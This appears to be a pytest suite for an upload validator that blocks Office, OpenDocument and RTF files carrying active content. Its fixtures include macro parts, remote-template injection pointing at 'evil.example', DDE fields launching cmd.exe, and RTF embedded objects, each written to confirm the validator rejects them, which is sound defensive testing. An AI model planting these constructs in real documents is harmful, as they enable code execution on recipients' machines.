"""Opt-in: Office, OpenDocument and RTF files that can run code fail with block_active_content."""

from __future__ import annotations

import io
import zipfile

import pytest

from upload_sentinel import UploadSentinel

EXTS = [".docx", ".xlsx", ".pptx", ".odt", ".rtf", ".doc", ".xls", ".txt"]
ON = UploadSentinel(allowed_extensions=EXTS, block_active_content=True)
OFF = UploadSentinel(allowed_extensions=EXTS)


def _active(result):
    return [f for f in result.findings if f.check == "active_content"]


def _fails(data: bytes, name: str) -> bool:
    result = ON.validate_bytes(data, name)
    f = _active(result)
    return not result.passed and len(f) == 1 and not f[0].passed and f[0].severity.value == "high"


def _passes(data: bytes, name: str) -> bool:
    result = ON.validate_bytes(data, name)
    return result.passed and [f.passed for f in _active(result)] == [True]


def _rezip(data: bytes, add: dict[str, bytes] | None = None, edit=None) -> bytes:
    """Copy an OOXML/ODF package, optionally adding parts or editing existing ones."""
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as src, zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            body = src.read(info)
            if edit is not None:
                body = edit(info.filename, body)
            dst.writestr(info, body)
        for name, body in (add or {}).items():
            dst.writestr(name, body)
    return out.getvalue()


def real_docx() -> bytes:
    docx = pytest.importorskip("docx")
    d = docx.Document()
    d.add_paragraph("Quarterly report")
    b = io.BytesIO()
    d.save(b)
    return b.getvalue()


def real_xlsx() -> bytes:
    openpyxl = pytest.importorskip("openpyxl")
    wb = openpyxl.Workbook()
    wb.active["A1"] = "total"
    b = io.BytesIO()
    wb.save(b)
    return b.getvalue()


def real_pptx() -> bytes:
    pptx = pytest.importorskip("pptx")
    p = pptx.Presentation()
    p.slides.add_slide(p.slide_layouts[0])
    b = io.BytesIO()
    p.save(b)
    return b.getvalue()


def real_odt() -> bytes:
    opendocument = pytest.importorskip("odf.opendocument")
    text = pytest.importorskip("odf.text")
    doc = opendocument.OpenDocumentText()
    doc.text.addElement(text.P(text="hello"))
    b = io.BytesIO()
    doc.write(b)
    return b.getvalue()


# ---- clean files pass -------------------------------------------------------------


@pytest.mark.parametrize(
    "make,name",
    [(real_docx, "a.docx"), (real_xlsx, "a.xlsx"), (real_pptx, "a.pptx"), (real_odt, "a.odt")],
)
def test_clean_office_files_pass(make, name):
    assert _passes(make(), name)


def test_clean_rtf_passes():
    assert _passes(b"{\\rtf1\\ansi{\\fonttbl\\f0 Arial;}\\f0 Hello \\b bold\\b0.}", "a.rtf")


def test_off_by_default():
    data = _rezip(real_docx(), add={"word/vbaProject.bin": b"x"})
    assert OFF.validate_bytes(data, "a.docx").passed


# ---- macros, ActiveX, embedded objects ---------------------------------------------


@pytest.mark.parametrize(
    "part",
    [
        "word/vbaProject.bin",
        "xl/VBAPROJECT.BIN",  # names compare case-insensitively
        "word/vbaData.xml",
        "word/activeX/activeX1.xml",
        "word/embeddings/oleObject1.bin",
        "word/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet.xlsm",
    ],
)
def test_macro_and_object_parts_fail(part):
    assert _fails(_rezip(real_docx(), add={part: b"x"}), "a.docx")


def test_macro_enabled_content_type_fails():
    def edit(name, body):
        if name == "[Content_Types].xml":
            return body.replace(
                b"wordprocessingml.document.main+xml",
                b"ms-word.document.macroEnabled.main+xml",
            )
        return body

    assert _fails(_rezip(real_docx(), edit=edit), "a.docx")


def test_embedded_plain_workbook_passes():
    data = _rezip(real_docx(), add={"word/embeddings/Microsoft_Excel_Worksheet.xlsx": real_xlsx()})
    assert _passes(data, "a.docx")


# ---- remote templates and objects (template injection) -----------------------------

REL = (
    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/'
    'relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/{kind}" Target="{target}" {mode}/></Relationships>'
)


@pytest.mark.parametrize("kind", ["attachedTemplate", "oleObject", "subDocument", "frame"])
def test_external_template_or_object_fails(kind):
    rel = REL.format(kind=kind, target="https://evil.example/t.dotm", mode='TargetMode="External"')
    data = _rezip(real_docx(), add={"word/_rels/settings.xml.rels": rel.encode()})
    assert _fails(data, "a.docx")


def test_attribute_order_and_quotes_do_not_matter():
    rel = (
        "<Relationships><Relationship TargetMode='External' Target='http://x/t.dotm' Id='r1' "
        "Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/"
        "attachedTemplate'/></Relationships>"
    )
    data = _rezip(real_docx(), add={"word/_rels/settings.xml.rels": rel.encode()})
    assert _fails(data, "a.docx")


def test_external_hyperlink_passes():
    rel = REL.format(kind="hyperlink", target="https://example.com", mode='TargetMode="External"')
    data = _rezip(real_docx(), add={"word/_rels/footer1.xml.rels": rel.encode()})
    assert _passes(data, "a.docx")


def test_internal_template_passes():
    rel = REL.format(kind="attachedTemplate", target="template.dotx", mode="")
    data = _rezip(real_docx(), add={"word/_rels/settings.xml.rels": rel.encode()})
    assert _passes(data, "a.docx")


# ---- DDE ---------------------------------------------------------------------------


def _with_field(*pieces: str) -> bytes:
    runs = "".join(
        f'<w:r><w:instrText xml:space="preserve">{p}</w:instrText></w:r>' for p in pieces
    )

    def edit(name, body):
        if name == "word/document.xml":
            return body.replace(b"</w:body>", f"<w:p>{runs}</w:p></w:body>".encode())
        return body

    return _rezip(real_docx(), edit=edit)


@pytest.mark.parametrize(
    "pieces",
    [
        (' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" ',),
        (" DD", "EAUTO c:\\\\x.exe ", '"a"'),  # split across runs, as Word does
        (" dde c:\\\\x.exe ",),
    ],
)
def test_dde_field_fails(pieces):
    assert _fails(_with_field(*pieces), "a.docx")


def test_ordinary_fields_pass():
    assert _passes(_with_field(" MERGEFIELD Hidden ", " PAGE "), "a.docx")


def test_excel_dde_link_fails():
    link = b'<externalLink><ddeLink ddeService="cmd"/></externalLink>'
    data = _rezip(real_xlsx(), add={"xl/externalLinks/externalLink1.xml": link})
    assert _fails(data, "a.xlsx")


# ---- OpenDocument macros -----------------------------------------------------------


@pytest.mark.parametrize("part", ["Basic/Standard/Module1.xml", "Scripts/python/x.py"])
def test_odf_macros_fail(part):
    assert _fails(_rezip(real_odt(), add={part: b"x"}), "a.odt")


# ---- RTF and legacy binary Office --------------------------------------------------


@pytest.mark.parametrize(
    "rtf",
    [
        b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}",
        b"{\\rtf1{\\objupdate\\objautlink x}}",
        b"{\\rtf1 hi \\OBJECT x}",  # control words are case-sensitive, but fail closed
    ],
)
def test_rtf_with_objects_fails(rtf):
    assert _fails(rtf, "a.rtf")


def test_rtf_found_by_header_under_another_name():
    assert _fails(b"{\\rtf1{\\object x}}", "a.txt")


@pytest.mark.parametrize("name", ["a.doc", "a.xls", "a.txt"])
def test_legacy_binary_office_fails_closed(name):
    cfb = bytes.fromhex("d0cf11e0a1b11ae1") + bytes(504)
    result = ON.validate_bytes(cfb, name)
    assert not result.passed
    assert "cannot be checked" in _active(result)[0].message


def test_an_opendocument_macro_fails_even_with_an_office_marker():
    data = _rezip(
        real_odt(),
        add={"[Content_Types].xml": b"<Types/>", "Basic/Standard/Module1.xml": b"<m/>"},
    )
    assert _fails(data, "a.odt")


def test_office_rules_still_apply_with_an_opendocument_marker():
    data = _rezip(real_docx(), add={"mimetype": b"application/vnd.oasis.opendocument.text"})
    assert _fails(_rezip(data, add={"word/vbaProject.bin": b"x"}), "a.docx")
